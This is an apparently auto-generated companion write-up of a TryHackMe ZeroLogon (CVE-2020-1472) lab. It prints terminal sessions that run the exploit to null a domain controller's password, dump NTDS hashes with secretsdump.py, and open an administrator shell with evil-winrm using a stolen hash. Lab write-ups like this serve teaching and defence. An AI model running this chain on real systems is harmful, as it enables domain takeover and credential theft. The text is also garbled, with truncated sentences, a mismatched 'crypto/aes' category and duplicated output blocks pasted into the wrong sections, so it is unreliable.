# ZeroLogon

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-36807D97E1EDB2F5`
> Repository: jesusgavancho/TryHackMe_and_HackTheBox
> Original path: ZeroLogon.md
> Source: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/ZeroLogon.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `aes`
**Platform:** Unknown
**Difficulty:** 

## Description

The purpose of this room is to shed light on the ZeroLogon vulnerability within an educational focus. This is done such that defenders can better understand the threat faced herein. The ZeroLogon vulnerability is approached from a "Proof of Concept" emphasis, providing a breakdown of the vulnerable method within this issue. TryHackMe does not condone illegal actions taken on the part of the individual. Zero Logon - The Zero Day Angle About The vulnerability - On September 14, Secura released a whitepaper for CVE-2020-1472, that allowed an attacker to go from Zero to Domain Admin in approximately one minute. They dubbed this vulnerability Zero Logon. Zero Logon is a purely statistics based at

## Concept

Modifying and Weaponizing the PoC PoC and You - Proof of Concepts are incredibly important to every exploit, without them, the exploit's are almost entirely theoretical. Fortunately, Secura was able to provide a working Proof of Concept for Zero Logon that was 90% of the way there. We simply need to make an additional call to change the password to a null value, recall Figure 3 from Task 1, Secura was even kind enough to give us the method that we need to call (NetrServerPasswordSet2). Looking up the method within the Microsoft Documentation, it's very similar to hNetSeverAuthenticate3, so we're going to re-use some of the same variables from that, as well as the structure. Analyzing the PoC

## Objective

Reproduce the documented solution for ZeroLogon and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Impacket Installation
- Lab It Up!
- Lab It Up! (command 2)

## Tools

python, git, impacket, evil-winrm, pycryptodome

## Phases

### analysis: Impacket Installation

Impacket Installation Git Clone Impacket - As a prior warning, Impacket can be quite fussy when it comes to some modules within nrpc.py, because of this, we recommend using the TryHackMe Attack Box. This will make the exploit run faster, additionally, we can attempt to provide better support via the Attack Box. Additionally, we are going to be using a Virtual Environment to Install Impacket. The instructions to install Impacket are as follows: python3 -m pip install virtualenv python3 -m virtual

Documented artifact:
┌──(kali㉿kali)-[~/Downloads]
└─$ mkdir zerologon_learning            
                                                                          
┌──(kali㉿kali)-[~/Downloads]
└─$ cd zerologon_learning  
                                                                          
┌──(kali㉿kali)-[~/Downloads/zerologon_learning]
└─$ ls
                                                                          
┌──(kali㉿kali)-[~/Downloads/zerologon_learning]
└─$ python3 -m pip install virtualenv
Defaulting to user installation because normal site-packages is not writeable
Requirement already satisfied: virtualenv in /usr/lib/python3/dist-packages (20.14.0+ds)
Requirement already satisfied: platformdirs=2 in /usr/lib/python3/dist-packages (from virtualenv) (2.5.1)
Requirement already satisfied: filelock=3.2 in /usr/lib/python3/dist-packages (from virtualenv) (3.6.0)
Requirement already satisfied: six=1.9.0 in /usr/lib/python3/dist-packages (from virtualenv) (1.16.0)
Requi

### analysis: Lab It Up!

Lab It Up Time to Play - Now that you've learned about Zero Logon, it's time to put your new found skills to the test and exploit this vulnerable Domain Controller! Ctrl+Z - After you get done, if you want to play around some more, instead of terminating the machine, you can simply issue the following command to reset the machine back to it's original state: powershell.exe -c 'Reset-ComputerMachinePassword' If you're confused on how to issue the command, you can simply Pass The Local Admin Hash

Documented artifact:
┌──(impacketEnv)─(kali㉿kali)-[~/Downloads/zerologon_learning]
└─$ python3 zeroLogon-NullPass.py DC01 {target_ip}           

 _____                   __                         
/ _  / ___ _ __ ___     / /  ___   __ _  ___  _ __  
\// / / _ \ '__/ _ \   / /  / _ \ / _` |/ _ \| '_ \ 
 / //\  __/ | | (_) | / /__| (_) | (_| | (_) | | | |
/____/\___|_|  \___/  \____/\___/ \__, |\___/|_| |_|
                                  |___/             
                Vulnerability Discovered by Tom Tervoort
                              Exploit by Ronnie Bartwitz
  
Performing authentication attempts...
Failure to Autheticate at attempt number: 444
Zero Logon successfully exploited, changing password.

**Expected:** rustscan -a {target_ip} --ulimit 5000 -b 65535 -- -A 
.----. .-. .-. .----..---.  .----. .---.   .--.  .-. .-.
| {}  }| { } |{ {__ {_   _}{ {__  /  ___} / {} \ |  `| |
| .-. \| {_} |.-._} } | |  .-._} }\     }/  /\  \| |\  |
`-' `-'`-----'`----'  `-'  `----'  `---' `-'  `-'`-' `-'
The Modern Day Port Scanner.

3389/tcp  open  ms-wbt-server syn-ack Microsoft Terminal Services
| rdp-ntlm-info: 
|   Target_Name: HOLOLIVE
|   NetBIOS_Domain_Name: HOLOLIVE
|   NetBIOS_Computer_Name: DC01
|   DNS_Domain_Name: hololive.local
|   DNS_Computer_Name: DC01.hololive.local
|   Product_Version: 10.0.17763
|_  System_Time: 2022-08-28T18:57:55+00:00
...
┌──(impacketEnv)─(kali㉿kali)-[~/Downloads/zerologon_learning]
└─$ secretsdump.py -just-dc -no-pass DC01\$@{target_ip}
Impacket v0.10.1.dev1+20220720.103933.3c6713e - Copyright 2022 SecureAuth Corporation

[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Using the DRSUAPI method to get NTDS.DIT secrets
Administrator:500:aad3b435b51404eeaad3b435b51404ee:3f3ef89114fb063e3d7fc23c20f65568:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
krbtgt:502:aad3b435b51404eeaad3b435b51404ee:2179ebfa86eb0e3cbab2bd

### analysis: Lab It Up! (command 2)

Lab It Up Time to Play - Now that you've learned about Zero Logon, it's time to put your new found skills to the test and exploit this vulnerable Domain Controller! Ctrl+Z - After you get done, if you want to play around some more, instead of terminating the machine, you can simply issue the following command to reset the machine back to it's original state: powershell.exe -c 'Reset-ComputerMachinePassword' If you're confused on how to issue the command, you can simply Pass The Local Admin Hash

Documented artifact:
┌──(impacketEnv)─(kali㉿kali)-[~/Downloads/zerologon_learning]
└─$ evil-winrm -u Administrator -H 3f3ef89114fb063e3d7fc23c20f65568 -i {target_ip}

Evil-WinRM shell v3.4

Warning: Remote path completions is disabled due to ruby limitation: quoting_detection_proc() function is unimplemented on this machine             

Data: For more information, check Evil-WinRM Github: https://github.com/Hackplayers/evil-winrm#Remote-path-completion                               

Info: Establishing connection to remote endpoint

*Evil-WinRM* PS C:\Users\Administrator\Documents> cd ..
*Evil-WinRM* PS C:\Users\Administrator> dir

    Directory: C:\Users\Administrator

Mode                LastWriteTime         Length Name
----                -------------         ------ ----
d-r---        9/16/2020   4:52 PM                3D Objects
d-r---        9/16/2020   4:52 PM                Contacts
d-r---        10/7/2020   5:13 PM                Desktop
d-r---        9/16/2020   4:52 PM

**Expected:** rustscan -a {target_ip} --ulimit 5000 -b 65535 -- -A 
.----. .-. .-. .----..---.  .----. .---.   .--.  .-. .-.
| {}  }| { } |{ {__ {_   _}{ {__  /  ___} / {} \ |  `| |
| .-. \| {_} |.-._} } | |  .-._} }\     }/  /\  \| |\  |
`-' `-'`-----'`----'  `-'  `----'  `---' `-'  `-'`-' `-'
The Modern Day Port Scanner.

3389/tcp  open  ms-wbt-server syn-ack Microsoft Terminal Services
| rdp-ntlm-info: 
|   Target_Name: HOLOLIVE
|   NetBIOS_Domain_Name: HOLOLIVE
|   NetBIOS_Computer_Name: DC01
|   DNS_Domain_Name: hololive.local
|   DNS_Computer_Name: DC01.hololive.local
|   Product_Version: 10.0.17763
|_  System_Time: 2022-08-28T18:57:55+00:00
...
┌──(impacketEnv)─(kali㉿kali)-[~/Downloads/zerologon_learning]
└─$ secretsdump.py -just-dc -no-pass DC01\$@{target_ip}
Impacket v0.10.1.dev1+20220720.103933.3c6713e - Copyright 2022 SecureAuth Corporation

[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Using the DRSUAPI method to get NTDS.DIT secrets
Administrator:500:aad3b435b51404eeaad3b435b51404ee:3f3ef89114fb063e3d7fc23c20f65568:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
krbtgt:502:aad3b435b51404eeaad3b435b51404ee:2179ebfa86eb0e3cbab2bd

## Source

- Repository: `jesusgavancho/TryHackMe_and_HackTheBox`
- Path: `ZeroLogon.md`
- Commit: `79a1966038832fba66dd39cfa0d8a08622530192`
- URL: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/ZeroLogon.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
